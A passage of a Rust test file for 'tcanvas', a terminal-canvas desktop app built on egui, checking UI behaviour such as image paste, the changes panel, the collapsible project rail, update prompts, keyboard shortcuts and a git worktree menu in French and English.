    let image = egui::ColorImage::new([2, 2], vec![egui::Color32::RED; 4]);
    h.state_mut().cards.set_clipboard(Box::new(tcanvas::features::terminal_card::FixedImageClipboard(image.clone())));
    let id = add_card(&mut h, "api", Pos2::ZERO);
    h.state_mut().dispatch(vec![Event::FocusCard(id.clone())]);
    steps(&mut h, 2);

    // Ctrl+V with an image: egui sends PasteImage. Then Ctrl+Shift+V reads the clipboard's image.
    h.event(egui::Event::PasteImage(std::sync::Arc::new(image)));
    ctrl_shift(&h, Key::V);
    steps(&mut h, 2);
    let written = String::from_utf8(h.state().cards.written(&id)).unwrap();
    let paths: Vec<&str> = written.split(".png").filter(|p| !p.is_empty()).collect();
    assert_eq!(paths.len(), 2, "one path per paste: {written}");
    assert!(written.starts_with(pasted.to_str().unwrap()) || cfg!(windows), "{written}");
    let files: Vec<_> = std::fs::read_dir(&pasted).unwrap().flatten().collect();
    assert_eq!(files.len(), 2);
    assert!(files.iter().all(|f| std::fs::read(f.path()).unwrap().starts_with(b"\x89PNG")));
}

#[test]
fn the_changes_button_opens_the_panel_on_diffs_and_commits() {
    let dir = temp_dir("changes-badge");
    let mut h = harness(&dir);
    add_project(&mut h, "api", Rect::from_min_size(Pos2::ZERO, Vec2::new(1000.0, 500.0)));
    h.state_mut().world.projects[0].cwd = Some("~/api".into());
    add_card(&mut h, "a", pos2(40.0, 40.0));
    steps(&mut h, 2);

    // Clean repo: the work is in the commits.
    let now = tcanvas::shell::world::unix_now();
    let AgentEvent::Changes(mut set) = changes("p-api", &[]) else { unreachable!() };
    let sha = "c".repeat(40);
    set.commits = vec![protocol::CommitInfo { sha: sha.clone(), summary: "feat: login".into(), author: "Claude".into(), time: now - 120 }];
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Changes(set))]);
    steps(&mut h, 2);

    h.get_by_label("Changements 0").click();
    steps(&mut h, 3);
    assert!(h.state().world.changes_open);
    assert!(h.query_by_label("Rien en cours : tout est commité.").is_some());
    assert!(h.query_by_label("Commit feat: login").is_some());
    assert!(h.state().agent_sent().contains(&protocol::AgentCmd::ShowCommit { key: "p-api".into(), sha: sha.clone() }), "\"Follow\" shows the latest commit");
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Diff {
        key: "p-api".into(),
        file: sha,
        text: format!("commit ccc\n\n    feat: login\n\n{}", diff_of("src/login.rs", "+new\n")),
        truncated: false,
        problem: None,
    })]);
    steps(&mut h, 3);
    assert!(h.query_by_label("+new").is_some(), "commit diff shown");
}

#[test]
fn a_canned_card_shows_fixed_output_and_ignores_typing() {
    let dir = temp_dir("canned");
    let mut h = harness(&dir);
    let id = add_card(&mut h, "demo", Pos2::ZERO);
    let app = h.state_mut();
    app.cards.show_canned(&app.world, &id, b"\x1b[1mcargo test\x1b[0m\r\ntest result: ok");
    steps(&mut h, 2);
    h.state_mut().world.focused = Some(id.clone());
    h.event(egui::Event::Text("ls".into()));
    steps(&mut h, 2);
    let text = h.state().cards.screen_text(&id).unwrap();
    assert!(text.starts_with("cargo test\ntest result: ok"), "{text}");
    assert!(h.state().cards.written(&id).is_empty(), "input goes to the (inert) terminal, not the test log");
}

/// Accessibility name of a project's row in the rail (without any mark), in the test's language.
fn project_row(name: &str) -> String {
    (i18n::t().open_project_a11y)(name)
}

/// Accessibility name of a linked project's chip.
fn linked_chip(name: &str) -> String {
    (i18n::t().linked_project_a11y)(name)
}

/// Accessibility name of a row in the list of projects to link.
fn link_row(name: &str) -> String {
    (i18n::t().link_to_a11y)(name)
}

/// Screen rectangle of the widget with this accessible label.
fn widget_rect(h: &Harness<'_, App>, label: &str) -> Rect {
    h.get_by_label(label).rect()
}

#[test]
fn the_open_project_fills_the_room() {
    let dir = temp_dir("free-grid");
    let mut h = harness(&dir);
    add_project(&mut h, "api", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
    add_project(&mut h, "web", Rect::from_min_size(pos2(0.0, 1200.0), Vec2::new(800.0, 500.0)));
    let a = add_card(&mut h, "a", pos2(40.0, 40.0));
    let b = add_card(&mut h, "b", pos2(700.0, 40.0));
    steps(&mut h, 2);

    h.get_by_label(&project_row("api")).click();
    steps(&mut h, 45);
    assert!(h.query_by_label("Grille libre").is_none(), "not an option");

    // Its name is in the header, above the tiles; its terminals share the whole room.
    assert!(header_rect(&h).contains_rect(widget_rect(&h, &project_title("api"))));
    let (a, b) = (screen_of(&h, &a), screen_of(&h, &b));
    let room = h.state().room();
    assert!(a.union(b).expand(8.0).contains_rect(room) && room.contains_rect(a.union(b)), "the room, all of it: {a:?} {b:?} in {room:?}");

    // The header renames the group.
    let title = widget_rect(&h, &project_title("api")).center();
    for _ in 0..2 {
        h.drag_at(title);
        h.step();
        h.drop_at(title);
        h.step();
    }
    steps(&mut h, 3);
    h.event(egui::Event::Text("Backend".into()));
    steps(&mut h, 2);
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    assert_eq!(project_name(&h, "p-api"), "Backend");
}

#[test]
fn an_open_group_offers_no_free_grid_option_in_english() {
    let dir = temp_dir("free-grid-en");
    let mut h = harness_in(&dir, Lang::En);
    add_project(&mut h, "api", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
    add_card(&mut h, "a", pos2(40.0, 40.0));
    steps(&mut h, 2);
    h.get_by_label(&project_row("api")).click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Free grid").is_none());
    assert!(h.query_by_label(&project_title("api")).is_some(), "the group is open");
}

#[test]
fn the_rail_shows_the_running_version() {
    let dir = temp_dir("version");
    let mut h = harness(&dir);
    steps(&mut h, 2);
    h.get_by_label(&format!("v{}", tcanvas::shell::version::current()));
}

fn release(version: &str, notes: &str) -> tcanvas::features::updates::release::Release {
    use tcanvas::features::updates::release::{self, Asset, Release};
    let files = [release::asset_name(cfg!(windows), version), release::SUMS.to_string()];
    Release {
        version: version.into(),
        notes: notes.into(),
        page: release::release_page(version),
        assets: files.into_iter().map(|name| Asset { url: format!("https://example.com/{name}"), name }).collect(),
    }
}

#[test]
fn a_newer_release_shows_the_update_button_a_toast_and_its_notes() {
    let dir = temp_dir("update");
    let mut h = harness(&dir);
    steps(&mut h, 2);
    assert!(h.query_by_label("Mettre à jour vers v99.0.1").is_none());
    h.state().updates.offer(vec![release("99.0.0", "### Added\n\n- **Older** thing"), release("99.0.1", "### Fixed\n\n- Newest fix")]);
    steps(&mut h, 3);
    assert_eq!(h.state().pending_toasts(), 1, "warned once");
    h.get_by_label("Mise à jour disponible");

    // Before updating: the notes of every version since the running one, newest first.
    h.get_by_label("Mettre à jour vers v99.0.1").click();
    steps(&mut h, 3);
    h.get_by_label("tcanvas v99.0.1 est disponible");
    h.get_by_label("•  Newest fix");
    h.get_by_label("•  Older thing");
    h.get_by_label("Mettre à jour et redémarrer");
    h.get_by_label("Plus tard").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("•  Newest fix").is_none());
    assert_eq!(*h.state().updates.phase(), tcanvas::features::updates::Phase::Idle, "nothing downloaded");
}

#[test]
fn the_update_button_in_english() {
    let dir = temp_dir("update-en");
    let mut h = harness_in(&dir, Lang::En);
    steps(&mut h, 2);
    h.state().updates.offer(vec![release("99.0.0", "- Something new")]);
    steps(&mut h, 3);
    h.get_by_label("Update to v99.0.0").click();
    steps(&mut h, 3);
    h.get_by_label("tcanvas v99.0.0 is available");
    h.get_by_label("Update and restart");
}

#[test]
fn the_version_label_opens_whats_new() {
    let dir = temp_dir("whats-new-label");
    let mut h = harness(&dir);
    steps(&mut h, 2);
    h.get_by_label(&format!("v{}", tcanvas::shell::version::current())).click();
    // The modal grows with the history for a few frames, then settles where it is centered.
    steps(&mut h, 10);
    let base = tcanvas::features::updates::version::base(tcanvas::shell::version::current());
    h.get_by_label(&format!("Quoi de neuf dans la v{base}"));
    // The whole history, not only the running version.
    h.get_by_label("v0.1.0");
    h.get_by_label("Fermer").click();
    steps(&mut h, 3);
    assert!(h.state().updates.dialog.is_none());
}

#[test]
fn whats_new_checks_for_updates_on_request() {
    let dir = temp_dir("check-now");
    let mut h = harness(&dir);
    steps(&mut h, 2);
    h.state_mut().updates.set_fetcher(|| Ok(vec![]));
    h.get_by_label(&format!("v{}", tcanvas::shell::version::current())).click();
    // The modal grows with the history for a few frames, then settles where it is centered.
    steps(&mut h, 10);
    h.get_by_label("Rechercher des mises à jour").click();
    wait_for_label(&mut h, "Vous avez la dernière version");

    // A newer release turns up: its notes replace "What's new", with no toast.
    h.state_mut().updates.set_fetcher(|| Ok(vec![release("99.0.1", "### Fixed\n\n- Newest fix")]));
    h.get_by_label("Rechercher des mises à jour").click();
    wait_for_label(&mut h, "tcanvas v99.0.1 est disponible");
    h.get_by_label("•  Newest fix");
    h.get_by_label("Mettre à jour et redémarrer");
    assert_eq!(h.state().pending_toasts(), 0);
}

#[test]
fn whats_new_check_button_in_english() {
    let dir = temp_dir("check-now-en");
    let mut h = harness_in(&dir, Lang::En);
    steps(&mut h, 2);
    h.state_mut().updates.set_fetcher(|| Err("offline".into()));
    h.get_by_label(&format!("v{}", tcanvas::shell::version::current())).click();
    // The modal grows with the history for a few frames, then settles where it is centered.
    steps(&mut h, 10);
    h.get_by_label("Check for updates").click();
    wait_for_label(&mut h, "Check failed");
}

/// Steps the harness until `label` shows up (an answer from a background thread).
fn wait_for_label(h: &mut Harness<'_, App>, label: &str) {
    for _ in 0..200 {
        steps(h, 1);
        if h.query_by_label(label).is_some() {
            return;
        }
        std::thread::sleep(std::time::Duration::from_millis(10));
    }
    panic!("{label}: never shown");
}

#[test]
fn whats_new_shows_once_after_an_update() {
    let dir = temp_dir("whats-new");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("updates.json"), r#"{"last_seen_version": "0.0.1"}"#).unwrap();
    let mut h = harness(&dir);
    steps(&mut h, 3);
    let base = tcanvas::features::updates::version::base(tcanvas::shell::version::current());
    h.get_by_label(&format!("Quoi de neuf dans la v{base}"));
    h.get_by_label("v0.1.0");
    drop(h);
    // Next start: already seen.
    let mut h = harness(&dir);
    steps(&mut h, 3);
    assert!(h.state().updates.dialog.is_none());
}

#[test]
fn ctrl_shift_k_lists_the_shortcuts_and_escape_closes_them() {
    let dir = temp_dir("shortcuts-key");
    let mut h = harness(&dir);
    add_card(&mut h, "api", Pos2::ZERO);
    steps(&mut h, 2);
    ctrl_shift(&h, Key::K);
    steps(&mut h, 2);
    assert!(h.state().shortcuts_open());
    h.get_by_label("Raccourcis clavier");
    h.get_by_label("Ctrl+Maj+P");
    h.get_by_label("Alt+clic droit");
    h.key_press(Key::Escape);
    steps(&mut h, 2);
    assert!(!h.state().shortcuts_open());
}

#[test]
fn the_rail_button_and_the_palette_open_the_shortcuts() {
    let dir = temp_dir("shortcuts-open");
    let mut h = harness(&dir);
    steps(&mut h, 2);
    h.get_by_label("Afficher les raccourcis clavier").click();
    steps(&mut h, 2);
    assert!(h.state().shortcuts_open());
    h.get_by_label("OK").click();
    steps(&mut h, 2);
    assert!(!h.state().shortcuts_open());

    ctrl_shift(&h, Key::P);
    steps(&mut h, 2);
    h.event(egui::Event::Text("raccourcis".into()));
    steps(&mut h, 2);
    h.key_press(Key::Enter);
    steps(&mut h, 2);
    assert!(!h.state().jump_open());
    assert!(h.state().shortcuts_open());
}

#[test]
fn shortcuts_window_in_english() {
    let dir = temp_dir("shortcuts-en");
    let mut h = harness_in(&dir, Lang::En);
    steps(&mut h, 2);
    ctrl_shift(&h, Key::K);
    steps(&mut h, 2);
    h.get_by_label("Keyboard shortcuts");
    h.get_by_label("Ctrl+Shift+K");
    h.get_by_label("This window");
}

// --- The rail --------------------------------------------------------------------------------

fn long_name(n: usize) -> String {
    format!("a-rather-long-project-name-that-never-fits-{n:02}")
}

fn many_projects(h: &mut Harness<'_, App>, count: usize) {
    for n in 0..count {
        add_project(h, &long_name(n), Rect::from_min_size(pos2(0.0, n as f32 * 1000.0), Vec2::new(800.0, 500.0)));
    }
}

/// The rows of the projects in the rail, in the order of the list, whether in view or not.
fn rail_rows(h: &Harness<'_, App>, count: usize) -> Vec<Rect> {
    (0..count).map(|n| widget_rect(h, &project_row(&long_name(n)))).collect()
}

#[test]
fn thirty_three_projects_scroll_and_the_open_one_is_in_view() {
    for (lang, go_to, new_project) in [(Lang::Fr, "Aller à un terminal ou à un projet", "Projet"), (Lang::En, "Go to a terminal or project", "Project")] {
        for count in [33, 100] {
            let dir = temp_dir(&format!("many-projects-{lang:?}-{count}"));
            let mut h = harness_in(&dir, lang);
            many_projects(&mut h, count);
            steps(&mut h, 4);
            // Between the head of the rail and its footer.
            let in_view = |h: &Harness<'_, App>, n: usize| {
                let row = widget_rect(h, &project_row(&long_name(n)));
                row.min.y > widget_rect(h, go_to).max.y && row.max.y <= widget_rect(h, new_project).min.y
            };
            let last = count - 1;
            assert!(in_view(&h, 0) && !in_view(&h, last), "{lang:?} {count}: the list is longer than the window");
            h.state_mut().dispatch(vec![Event::EnterSpace(format!("p-{}", long_name(last)))]);
            steps(&mut h, 60);
            assert!(in_view(&h, last) && !in_view(&h, 0), "{lang:?} {count}: the open one was scrolled into view");

            // Only when it changes: the user scrolls away and stays there.
            let over = widget_rect(&h, &project_row(&long_name(last))).center();
            wheel_at(&mut h, over, 5000.0);
            steps(&mut h, 60);
            assert!(in_view(&h, 0) && !in_view(&h, last), "{lang:?} {count}: the list stays where it was scrolled");
            h.get_by_label(&project_row(&long_name(1))).click();
            steps(&mut h, 4);
            assert_eq!(h.state().world.space, Some(format!("p-{}", long_name(1))), "one click");
        }
    }
}

#[test]
fn long_names_never_overlap_in_a_900_point_window() {
    for lang in [Lang::Fr, Lang::En] {
        let dir = temp_dir(&format!("long-names-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        h.set_size(Vec2::new(900.0, 700.0));
        many_projects(&mut h, 33);
        steps(&mut h, 3);
        assert_eq!(h.state().room().min.x, 56.0, "collapsed in a narrow window");
        h.get_by_label(if lang == Lang::Fr { "Déplier la colonne" } else { "Expand the rail" }).click();
        steps(&mut h, 3);
        let room = h.state().room();
        assert_eq!(room.min.x, 288.0, "it can still be expanded");
        let rows = rail_rows(&h, 33);
        for (n, row) in rows.iter().enumerate() {
            assert!(row.min.x >= 0.0 && row.max.x <= room.min.x, "{n}: {row:?}");
        }
        assert!(rows.windows(2).all(|w| w[0].max.y <= w[1].min.y), "{rows:?}");
    }
}

#[test]
fn a_narrow_window_collapses_the_rail_for_as_long_as_it_is_narrow() {
    let dir = temp_dir("rail-narrow");
    let mut h = harness(&dir);
    three_projects(&mut h);
    let left = |h: &Harness<'_, App>| h.state().room().min.x;
    let resize = |h: &mut Harness<'_, App>, width: f32| {
        h.set_size(Vec2::new(width, 800.0));
        steps(h, 3);
    };
    assert_eq!(left(&h), 288.0);
    resize(&mut h, 999.0);
    assert_eq!((left(&h), h.state().world.rail_collapsed), (56.0, false), "the choice is kept");
    h.get_by_label("Déplier la colonne").click();
    steps(&mut h, 3);
    assert_eq!((left(&h), h.state().world.rail_collapsed), (288.0, false));
    // Wide, then narrow again: it starts collapsed.
    resize(&mut h, 1000.0);
    assert_eq!(left(&h), 288.0);
    resize(&mut h, 900.0);
    assert_eq!(left(&h), 56.0);
    // Collapsed by choice: expanding it in a narrow window does not change that either.
    resize(&mut h, 1400.0);
    h.get_by_label("Replier la colonne").click();
    steps(&mut h, 3);
    assert_eq!((left(&h), h.state().world.rail_collapsed), (56.0, true));
    resize(&mut h, 900.0);
    h.get_by_label("2 autres projets").click();
    steps(&mut h, 3);
    assert_eq!((left(&h), h.state().world.rail_collapsed), (288.0, true));
    resize(&mut h, 1400.0);
    assert_eq!(left(&h), 56.0);
}

#[test]
fn the_collapsed_rail_survives_a_restart() {
    let dir = temp_dir("rail-restart");
    {
        let mut h = harness_in(&dir, Lang::En);
        three_projects(&mut h);
        h.get_by_label("Collapse the rail").click();
        steps(&mut h, 3);
        h.state_mut().save_now();
    }
    let mut h = harness_in(&dir, Lang::En);
    steps(&mut h, 3);
    assert_eq!(h.state().room().min.x, 56.0);
    assert!(h.query_by_label("Expand the rail").is_some() && h.query_by_label("2 more projects").is_some());
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn the_collapsed_rail_shows_the_open_project_among_many_waiting_ones() {
    let dir = temp_dir("rail-squares-many");
    let mut h = harness_in(&dir, Lang::En);
    for n in 0..40 {
        let x = n as f32 * 3000.0;
        add_project(&mut h, &format!("p{n:02}"), Rect::from_min_size(pos2(x, 0.0), Vec2::new(1400.0, 500.0)));
        let card = add_card(&mut h, &format!("claude {n}"), pos2(x + 20.0, 20.0));
        h.state_mut().world.card_mut(&card).unwrap().project = Some(format!("p-p{n:02}"));
        set_status(&mut h, &card, TermStatus::WaitingInput);
    }
    h.get_by_label("Collapse the rail").click();
    steps(&mut h, 3);
    h.state_mut().dispatch(vec![Event::EnterSpace("p-p35".into())]);
    steps(&mut h, 30);
    let square = h.get_by_label("Open project p35, waiting for input").rect();
    let plus = h.get_by_label("Project").rect();
    assert!(square.min.y > 60.0 && square.max.y <= plus.min.y, "{square:?} above {plus:?}");
    // A project can be created from there too.
    h.get_by_label("Project").click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.projects.len(), 41);
}

#[test]
fn a_terminal_opened_from_the_header_with_the_keyboard_takes_the_typing() {
    let dir = temp_dir("header-keyboard");
    let mut h = harness_in(&dir, Lang::En);
    three_projects(&mut h);
    let before = h.state().world.cards.len();
    h.get_by_label("Terminal").focus();
    steps(&mut h, 2);
    h.key_press(Key::Enter);
    steps(&mut h, 45);
    assert_eq!(h.state().world.cards.len(), before + 1);
    let card = h.state().world.cards.last().unwrap().id.clone();
    assert_eq!(h.state().world.focused.as_deref(), Some(card.as_str()));
    h.event(egui::Event::Text("ls".into()));
    steps(&mut h, 2);
    assert_eq!(h.state().cards.written(&card), b"ls");
}

#[test]
fn a_terminal_row_opened_with_the_keyboard_gives_the_typing_to_its_terminal() {
    let dir = temp_dir("rail-keyboard");
    let mut h = harness_in(&dir, Lang::En);
    three_projects(&mut h);
    let card = add_card(&mut h, "shell", pos2(20.0, 20.0));
    h.state_mut().dispatch(vec![Event::Unfocus]);
    steps(&mut h, 3);
    h.get_by_label_contains("Terminal shell").focus();
    steps(&mut h, 2);
    h.key_press(Key::Enter);
    steps(&mut h, 45);
    assert_eq!(h.state().world.focused.as_deref(), Some(card.as_str()));
    h.event(egui::Event::Text("ls".into()));
    steps(&mut h, 2);
    assert_eq!(h.state().cards.written(&card), b"ls");
    // The same from a row of the queue.
    set_status(&mut h, &card, TermStatus::WaitingInput);
    h.state_mut().dispatch(vec![Event::Unfocus]);
    steps(&mut h, 3);
    h.get_by(|n| n.label().is_some_and(|l| l.starts_with("shell, "))).focus();
    steps(&mut h, 2);
    h.key_press(Key::Enter);
    steps(&mut h, 45);
    h.event(egui::Event::Text("y".into()));
    steps(&mut h, 2);
    assert_eq!(h.state().cards.written(&card), b"lsy");
}

#[test]
fn the_collapsed_rail_keeps_the_open_project_and_the_waiting_ones() {
    let dir = temp_dir("rail-squares");
    let mut h = harness_in(&dir, Lang::En);
    three_projects(&mut h);
    let card = add_card(&mut h, "claude", pos2(6020.0, 20.0));
    set_status(&mut h, &card, TermStatus::WaitingInput);
    h.get_by_label("Collapse the rail").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Open project api").is_some() && h.query_by_label("Open project web").is_none());
    assert!(h.query_by_label("1 more project").is_some());
    h.get_by_label_contains("Open project db, waiting for input").click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.space.as_deref(), Some("p-db"));
    assert!(h.query_by_label("Open project api").is_none(), "nothing waits there");
    // A long command that finished in the open project, not looked at yet.
    set_status(&mut h, &card, TermStatus::Idle);
    h.state_mut().world.card_mut(&card).unwrap().attention = true;
    h.step();
    assert!(h.query_by_label("Open project db, needs attention").is_some());
}

#[test]
fn toggling_the_rail_gives_its_room_to_the_tiles() {
    let dir = temp_dir("rail-framing");
    let mut h = harness(&dir);
    add_project(&mut h, "api", Rect::from_min_size(Pos2::ZERO, Vec2::new(1200.0, 800.0)));
    let card = add_card(&mut h, "server", pos2(0.0, 0.0));
    add_card(&mut h, "logs", pos2(1100.0, 700.0));
    h.state_mut().dispatch(vec![Event::EnterSpace("p-api".into())]);
    steps(&mut h, 3);
    let left = |h: &Harness<'_, App>| screen_of(h, &card).min.x - h.state().room().min.x;
    let gap = left(&h);
    assert!(gap > 0.0 && gap < 12.0, "against the room's left edge: {gap}");
    for label in ["Replier la colonne", "Déplier la colonne"] {
        let before = h.state().room();
        h.get_by_label(label).click();
        steps(&mut h, 3);
        assert_ne!(h.state().room(), before, "{label}: the room changed");
        assert_eq!(left(&h), gap, "{label}: the tiles follow it");
        assert!(shows_project(&h, "p-api"));
    }
    // Collapsed by a window getting narrow: the same.
    h.set_size(Vec2::new(950.0, 900.0));
    steps(&mut h, 3);
    assert_eq!(h.state().room().min.x, 56.0);
    assert_eq!(left(&h), gap);
}

#[test]
fn toasts_stay_clear_of_the_rail() {
    let dir = temp_dir("rail-toasts");
    let mut h = harness(&dir);
    tasks_group(&mut h);
    let inform = || Event::Inform { title: "Un titre".into(), body: "Un texte".into() };
    h.state_mut().dispatch(vec![inform()]);
    let clear = |h: &Harness<'_, App>| {
        let (toast, canvas) = (h.get_by_label("Un titre").rect(), h.state().room());
        assert!(canvas.contains_rect(toast) && toast.min.x < canvas.min.x + 60.0 && toast.max.y > canvas.max.y - 80.0, "{toast:?} in {canvas:?}");
    };
    steps(&mut h, 3);
    clear(&h);
    for ev in [Event::ToggleTasks, Event::ToggleRail] {
        h.state_mut().dispatch(vec![ev]);
        steps(&mut h, 3);
        clear(&h);
    }
}

#[test]
fn the_chips_keep_the_projects_with_agents_or_changes() {
    for (lang, all, agents, modified, none) in
        [(Lang::Fr, "Tous 3", "Agents 1", "Modifiés 0", "Aucun dossier lié n'a de changements."), (Lang::En, "All 3", "Agents 1", "Modified 0", "No linked folder has changes.")]
    {
        let dir = temp_dir(&format!("rail-lists-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        three_projects(&mut h);
        let card = add_card(&mut h, "claude", pos2(3020.0, 20.0));
        let session = h.state().world.card(&card).unwrap().session();
        let Event::Agent(AgentEvent::Session(info)) = session_info(&session, TermStatus::Running, 1, 0) else { unreachable!() };
        h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Session(SessionInfo { command: Some("claude".into()), ..info }))]);
        steps(&mut h, 2);
        let listed = |h: &Harness<'_, App>| ["api", "web", "db"].map(|n| h.query_by_label_contains(&project_row(n)).is_some());
        assert_eq!(listed(&h), [true; 3]);
        h.get_by_label(agents).click();
        steps(&mut h, 2);
        assert_eq!(listed(&h), [false, true, false], "{lang:?}");
        h.get_by_label(modified).click();
        steps(&mut h, 2);
        assert_eq!(listed(&h), [false; 3]);
        assert!(h.query_by_label(none).is_some());
        h.get_by_label(all).click();
        steps(&mut h, 2);
        assert_eq!(listed(&h), [true; 3]);
    }
}

#[test]
fn the_rail_goes_to_the_palette_and_creates_a_first_project() {
    let dir = temp_dir("rail-empty");
    let mut h = harness(&dir);
    steps(&mut h, 2);
    h.get_by_label("Aucun projet pour l'instant.");
    h.get_by_label("Aller à un terminal ou à un projet").click();
    steps(&mut h, 2);
    assert!(h.state().jump_open());
    h.key_press(Key::Escape);
    steps(&mut h, 2);
    // Collapsed, without any project: still usable.
    h.state_mut().dispatch(vec![Event::ToggleRail]);
    steps(&mut h, 3);
    h.get_by_label("Aller à un terminal ou à un projet").click();
    steps(&mut h, 2);
    assert!(h.state().jump_open());
    h.key_press(Key::Escape);
    h.state_mut().dispatch(vec![Event::ToggleRail]);
    steps(&mut h, 3);
    h.get_by_label("Projet").click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.projects.len(), 1);
    assert!(h.state().projects_editing(), "ready to be named");
}

#[test]
fn a_pending_update_shows_on_the_collapsed_rail() {
    let dir = temp_dir("rail-update");
    let mut h = harness_in(&dir, Lang::En);
    three_projects(&mut h);
    h.state_mut().dispatch(vec![Event::ToggleRail]);
    h.state().updates.offer(vec![release("99.0.1", "### Fixed\n\n- Newest fix")]);
    steps(&mut h, 3);
    let button = widget_rect(&h, "Update to v99.0.1");
    assert!(button.max.x <= 56.0, "{button:?}");
    h.get_by_label("Update to v99.0.1").click();
    steps(&mut h, 3);
    h.get_by_label("tcanvas v99.0.1 is available");
}

// --- Worktrees -------------------------------------------------------------------------------

fn worktree(path: &str, main: bool, branch: &str) -> protocol::Worktree {
    protocol::Worktree {
        path: path.into(),
        head: Some("a".repeat(40)),
        branch: Some(branch.into()),
        detached: false,
        main,
        bare: false,
        locked: false,
        lock_reason: None,
        prunable: false,
        dirty: Some(false),
        ahead: Some(0),
        behind: Some(0),
        merged: None,
        last_commit: Some(tcanvas::shell::world::unix_now() - 3600),
        branch_deletable: false,
        reflog_commits: false,
        new_branch: false,
        status_mark: None,
    }
}

/// The `shop` repository: its main checkout, an unmerged and dirty worktree nested in it, and a
/// merged one next to it.
fn shop_worktrees(key: &str) -> Event {
    let invoices = protocol::Worktree { dirty: Some(true), ahead: Some(6), behind: Some(12), merged: Some(false), ..worktree("/home/me/shop/.claude/worktrees/invoices", false, "feat/invoices") };
    let taxes = protocol::Worktree { ahead: Some(0), behind: Some(3), merged: Some(true), branch_deletable: true, ..worktree("/home/me/shop-taxes", false, "taxes") };
    let list = protocol::WorktreeList {
        key: key.into(),
        repo: Some("/home/me/shop".into()),
        default_branch: Some("main".into()),
        worktrees: vec![worktree("/home/me/shop", true, "main"), invoices, taxes],
        merged_branches: vec![],
    };
    Event::Agent(AgentEvent::Worktrees(list))
}

/// Group `shop` linked to its repository and opened, with a terminal in the main checkout and
/// one in the nested worktree.
fn shop_group(h: &mut Harness<'_, App>) -> (String, String) {
    let id = add_project(h, "shop", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
    h.state_mut().world.projects[0].cwd = Some("/home/me/shop".into());
    let main = add_card(h, "front", pos2(40.0, 40.0));
    let nested = add_card(h, "pdf", pos2(700.0, 40.0));
    h.state_mut().world.card_mut(&main).unwrap().cwd = Some("/home/me/shop/src".into());
    h.state_mut().world.card_mut(&nested).unwrap().cwd = Some("/home/me/shop/.claude/worktrees/invoices/".into());
    // Already open: this frames it, with a flight.
    h.state_mut().dispatch(vec![Event::EnterSpace(id)]);
    steps(h, 45);
    (main, nested)
}

#[test]
fn the_branch_menu_lists_the_repository_and_its_terminals() {
    let dir = temp_dir("worktrees");
    let mut h = harness(&dir);
    let (main, nested) = shop_group(&mut h);
    assert!(h.query_by_label_contains("Branche main").is_none(), "nothing before the agent answers");
    h.state_mut().dispatch(vec![shop_worktrees("p-shop")]);
    steps(&mut h, 3);

    assert!(h.query_by_label("Branche main et 2 autres, 1 à relire, 1 à nettoyer, 1 avec des modifications non commitées").is_some());
    branch_menu(&mut h);
    for label in ["main", "copie principale", "Modifications non commitées", "invoices", "shop-taxes", "feat/invoices", "↑6 ↓12", "fusionnée", "aucun terminal", "taxes", "front", "pdf"] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
    // Each terminal under its worktree, the nested one under the linked worktree.
    let attributed = |id: &str| h.state().world.card_worktrees.get(id).map(|w| w.path.clone());
    assert_eq!(attributed(&main).as_deref(), Some("/home/me/shop"));
    assert_eq!(attributed(&nested).as_deref(), Some("/home/me/shop/.claude/worktrees/invoices"));

    // The badges in the card headers.
    let badge = h.get_by_label("Branche : feat/invoices · invoices").rect();
    let card = screen_of(&h, &nested);
    assert!(card.contains_rect(badge) && badge.max.y <= card.min.y + 28.0 + 1.0, "in the title bar: {badge:?} {card:?}");
    assert!(h.query_by_label("Branche : main").is_some());

    // Clicking a terminal in the menu flies to it.
    h.get_by_label("pdf").click();
    steps(&mut h, 60);
    assert_eq!(h.state().world.focused.as_deref(), Some(nested.as_str()));
    assert!(h.query_by_label("Worktrees").is_none(), "the menu closes");

    // With only the main checkout left, the button says its branch alone; the badge stays.
    let only_main = protocol::WorktreeList {
        key: "p-shop".into(),
        repo: Some("/home/me/shop".into()),
        default_branch: Some("main".into()),
        worktrees: vec![worktree("/home/me/shop", true, "main")],
        merged_branches: vec![],
    };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Worktrees(only_main))]);
    steps(&mut h, 3);
    assert!(h.query_by_label("Branche main").is_some());
    assert_eq!(h.query_all_by_label("Branche : main").count(), 2, "both terminals now in the main checkout");
    assert!(h.query_by_label_contains("Branche : feat/invoices").is_none());
}

/// Worktrees listed, gone or linked: the tiles keep their place.
#[test]
fn cards_stay_put_when_worktrees_appear() {
    let dir = temp_dir("worktrees-still");
    let mut h = harness(&dir);
    let (main, _) = shop_group(&mut h);
    let on_screen = |h: &Harness<'_, App>| screen_of(h, &main);
    assert!(shows_project(&h, "p-shop"), "under the header");
    let (before, room) = (on_screen(&h), h.state().room());
    for (list, others) in [(shop_worktrees("p-shop"), true), (only_main("p-shop"), false)] {
        h.state_mut().dispatch(vec![list]);
        steps(&mut h, 3);
        assert_eq!(h.query_by_label("Branche main").is_none(), others, "the button says so");
        assert_eq!((h.state().room(), on_screen(&h)), (room, before));
    }
}

fn worktree_changes(key: &str, root: &str, branch: &str, file: &str) -> Event {
    let AgentEvent::Changes(set) = changes(key, &[(file, tcanvas::shell::world::unix_now() - 60)]) else { unreachable!() };
    Event::Agent(AgentEvent::Changes(protocol::ChangeSet { root: Some(root.into()), branch: Some(branch.into()), ..set }))
}

/// The worktrees the open branch menu marks as shown in the panel.
fn marked_worktrees(h: &Harness<'_, App>) -> Vec<String> {
    use egui_kittest::kittest::NodeT as _;
    let pressed = |n: &egui_kittest::Node<'_>| n.accesskit_node().toggled() == Some(egui::accesskit::Toggled::True);
